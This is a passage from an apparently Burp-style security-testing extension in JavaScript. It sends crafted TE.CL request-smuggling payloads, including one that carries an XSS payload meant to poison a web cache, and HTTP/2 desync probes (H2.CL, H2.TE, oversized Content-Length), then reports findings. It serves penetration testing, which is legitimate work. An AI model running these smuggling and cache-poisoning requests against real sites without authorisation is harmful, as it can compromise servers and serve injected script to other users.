                "or the cache was not affected. Desync may still exist but without cache impact.");
        }
    }

    // Step 4: Also try TE.CL variant
    callbacks.printOutput("[Request Smuggler] Step 4: Trying TE.CL smuggling variant...");
    var teclSmuggleBody = "5e\r\n" +
        "POST " + path + " HTTP/1.1\r\n" +
        "Host: " + host + "\r\n" +
        "Content-Type: text/html\r\n" +
        "Content-Length: " + xssPayload.length + "\r\n" +
        "\r\n" +
        xssPayload + "\r\n" +
        "0\r\n\r\n";

    var teclHeaders = copyHeaders(originalHeaders);
    teclHeaders["Content-Type"] = "application/x-www-form-urlencoded";
    teclHeaders["Transfer-Encoding"] = "chunked";
    teclHeaders["Content-Length"] = "4";

    var teclResp = helpers.makeHttpRequest("POST", targetURL, teclHeaders, teclSmuggleBody);
    if (teclResp) {
        callbacks.printOutput("[Request Smuggler] TE.CL smuggle attempt: HTTP " + teclResp.status);
    }

    // Verify TE.CL cache
    var verify3 = helpers.makeHttpRequest("GET", targetURL, verifyHeaders, "");
    if (verify3 && verify3.body && verify3.body.indexOf(marker) !== -1) {
        callbacks.printOutput("[Request Smuggler] FINDING: Cache poisoning via TE.CL confirmed!");
        helpers.reportFinding(
            "Cache Poisoning via TE.CL Request Smuggling",
            "critical",
            "Cache poisoning confirmed via TE.CL smuggling at " + targetURL + ". Marker: " + marker,
            targetURL
        );
        findings.push({ name: "TE.CL cache poisoning confirmed", severity: "critical" });
    }

    if (findings.length === 0) {
        callbacks.printOutput("[Request Smuggler] Result: Cache poisoning not confirmed. Manual investigation recommended.");
    } else {
        callbacks.printOutput("[Request Smuggler] Result: " + findings.length + " cache poisoning confirmation(s).");
    }
    callbacks.printOutput("[Request Smuggler] === Cache Poisoning test complete ===\n");
    return findings.length > 0 ? findings : null;
});

// --- HTTP/2 Desync ---

callbacks.addContextMenuItem("Test HTTP/2 Desync", "test-h2-desync");
callbacks.registerContextMenuHandler("test-h2-desync", function(targetURL, requestData) {
    callbacks.printOutput("\n[Request Smuggler] === HTTP/2 Desync Test on " + targetURL + " ===");
    callbacks.printOutput("[Request Smuggler] Testing H2.CL and H2.TE downgrade-based smuggling vectors.");

    var originalHeaders = (requestData && requestData.headers) ? requestData.headers : {};
    var host = getHost(targetURL);
    var findings = [];

    // Baseline
    var baselineStart = Date.now();
    var baseline = helpers.makeHttpRequest("GET", targetURL, originalHeaders, "");
    var baselineTime = Date.now() - baselineStart;
    if (!baseline || !baseline.status) {
        callbacks.printOutput("[Request Smuggler] ERROR: Could not reach target.");
        return null;
    }
    callbacks.printOutput("[Request Smuggler] Baseline: HTTP " + baseline.status + " in " + baselineTime + "ms");

    // Check for HTTP/2 indicators
    var isH2 = false;
    if (baseline.headers) {
        var via = getHeader(baseline.headers, "Via");
        var altSvc = getHeader(baseline.headers, "Alt-Svc");
        if (via && (via.indexOf("2") !== -1 || via.indexOf("h2") !== -1)) isH2 = true;
        if (altSvc && altSvc.indexOf("h2") !== -1) isH2 = true;
    }

    // Even if we cannot detect H2, the proxy may perform H2->H1 downgrade
    callbacks.printOutput("[Request Smuggler] HTTP/2 indicators: " + (isH2 ? "detected" : "not detected (testing anyway)"));

    // H2.CL: HTTP/2 request with Content-Length that disagrees with body
    // When front-end uses H2 (no CL needed) but back-end gets H1 with CL, smuggling is possible
    callbacks.printOutput("[Request Smuggler] Testing H2.CL: Content-Length shorter than body...");
    var h2clHeaders = copyHeaders(originalHeaders);
    h2clHeaders["Content-Type"] = "application/x-www-form-urlencoded";
    h2clHeaders["Content-Length"] = "0";

    var h2clBody = "GET /h2cl-smuggle-probe HTTP/1.1\r\nHost: " + host + "\r\nFoo: bar\r\n\r\n";
    var h2clStart = Date.now();
    var h2clResp = helpers.makeHttpRequest("POST", targetURL, h2clHeaders, h2clBody);
    var h2clTime = Date.now() - h2clStart;

    if (h2clResp) {
        callbacks.printOutput("[Request Smuggler] H2.CL probe: HTTP " + h2clResp.status + " in " + h2clTime + "ms");
        if (h2clTime > baselineTime + 5000) {
            callbacks.printOutput("[Request Smuggler] FINDING: H2.CL timing anomaly detected!");
            helpers.reportFinding(
                "HTTP/2 Desync: H2.CL Potential",
                "high",
                "H2.CL desync potential detected at " + targetURL + ". A request with Content-Length: 0 but a larger " +
                "body caused a " + h2clTime + "ms response (baseline: " + baselineTime + "ms). If the front-end uses " +
                "HTTP/2 and the back-end uses HTTP/1.1, the extra body content may be treated as the start of the next request.",
                targetURL
            );
            findings.push({ name: "H2.CL timing anomaly", severity: "high" });
        }
        if (h2clResp.body && h2clResp.body.indexOf("h2cl-smuggle-probe") !== -1) {
            callbacks.printOutput("[Request Smuggler] FINDING: Smuggled request reflected in response!");
            helpers.reportFinding(
                "HTTP/2 Desync: H2.CL Smuggling Confirmed",
                "critical",
                "H2.CL smuggling confirmed at " + targetURL + ". The smuggled GET request was reflected in the response body.",
                targetURL
            );
            findings.push({ name: "H2.CL smuggling confirmed", severity: "critical" });
        }
    }

    // H2.TE: Transfer-Encoding in HTTP/2 (should be forbidden but some servers accept it)
    callbacks.printOutput("[Request Smuggler] Testing H2.TE: Transfer-Encoding in HTTP/2 context...");
    var h2teHeaders = copyHeaders(originalHeaders);
    h2teHeaders["Content-Type"] = "application/x-www-form-urlencoded";
    h2teHeaders["Transfer-Encoding"] = "chunked";

    var smuggledReq = "GET /h2te-smuggle-probe HTTP/1.1\r\nHost: " + host + "\r\n\r\n";
    var h2teBody = "0\r\n\r\n" + smuggledReq;
    h2teHeaders["Content-Length"] = String(h2teBody.length);

    var h2teStart = Date.now();
    var h2teResp = helpers.makeHttpRequest("POST", targetURL, h2teHeaders, h2teBody);
    var h2teTime = Date.now() - h2teStart;

    if (h2teResp) {
        callbacks.printOutput("[Request Smuggler] H2.TE probe: HTTP " + h2teResp.status + " in " + h2teTime + "ms");
        if (h2teTime > baselineTime + 5000) {
            callbacks.printOutput("[Request Smuggler] FINDING: H2.TE timing anomaly detected!");
            helpers.reportFinding(
                "HTTP/2 Desync: H2.TE Potential",
                "high",
                "H2.TE desync potential detected at " + targetURL + ". Transfer-Encoding: chunked was accepted " +
                "in what appears to be an HTTP/2 connection (" + h2teTime + "ms, baseline: " + baselineTime + "ms). " +
                "The back-end may process the chunked body differently than the front-end.",
                targetURL
            );
            findings.push({ name: "H2.TE timing anomaly", severity: "high" });
        }
        if (h2teResp.body && h2teResp.body.indexOf("h2te-smuggle-probe") !== -1) {
            callbacks.printOutput("[Request Smuggler] FINDING: H2.TE smuggled request reflected!");
            helpers.reportFinding(
                "HTTP/2 Desync: H2.TE Smuggling Confirmed",
                "critical",
                "H2.TE smuggling confirmed at " + targetURL + ". Transfer-Encoding in HTTP/2 context allowed smuggling.",
                targetURL
            );
            findings.push({ name: "H2.TE smuggling confirmed", severity: "critical" });
        }
    }

    // H2.CL with mismatched CL
    callbacks.printOutput("[Request Smuggler] Testing H2.CL with oversized Content-Length...");
    var h2clBigHeaders = copyHeaders(originalHeaders);
    h2clBigHeaders["Content-Type"] = "application/x-www-form-urlencoded";
    h2clBigHeaders["Content-Length"] = "100";

    var h2clBigStart = Date.now();
    var h2clBigResp = helpers.makeHttpRequest("POST", targetURL, h2clBigHeaders, "x=1");
    var h2clBigTime = Date.now() - h2clBigStart;

    if (h2clBigResp) {
        callbacks.printOutput("[Request Smuggler] H2.CL oversized: HTTP " + h2clBigResp.status + " in " + h2clBigTime + "ms");
        if (h2clBigTime > baselineTime + 5000) {
            callbacks.printOutput("[Request Smuggler] FINDING: H2.CL with oversized CL caused timeout -- back-end waiting for more data!");
            helpers.reportFinding(
                "HTTP/2 Desync: H2.CL Oversized Content-Length",
                "high",
                "H2.CL desync detected at " + targetURL + ". An HTTP/2 request with Content-Length: 100 but only 3 bytes " +
                "of body caused a " + h2clBigTime + "ms delay, suggesting the back-end is waiting for more data.",
                targetURL
            );
            findings.push({ name: "H2.CL oversized CL", severity: "high" });
        }
    }

    if (findings.length === 0) {
        callbacks.printOutput("[Request Smuggler] Result: No HTTP/2 desync vectors detected.");
    } else {
        callbacks.printOutput("[Request Smuggler] Result: " + findings.length + " HTTP/2 desync vector(s) found.");
    }
    callbacks.printOutput("[Request Smuggler] === HTTP/2 Desync test complete ===\n");
    return findings.length > 0 ? findings : null;
});

callbacks.printOutput("[Request Smuggler] v3 loaded — passive smuggling detection + active CL.TE/TE.CL/TE.TE/CRLF/CL confusion/cache poisoning/H2 desync probing");
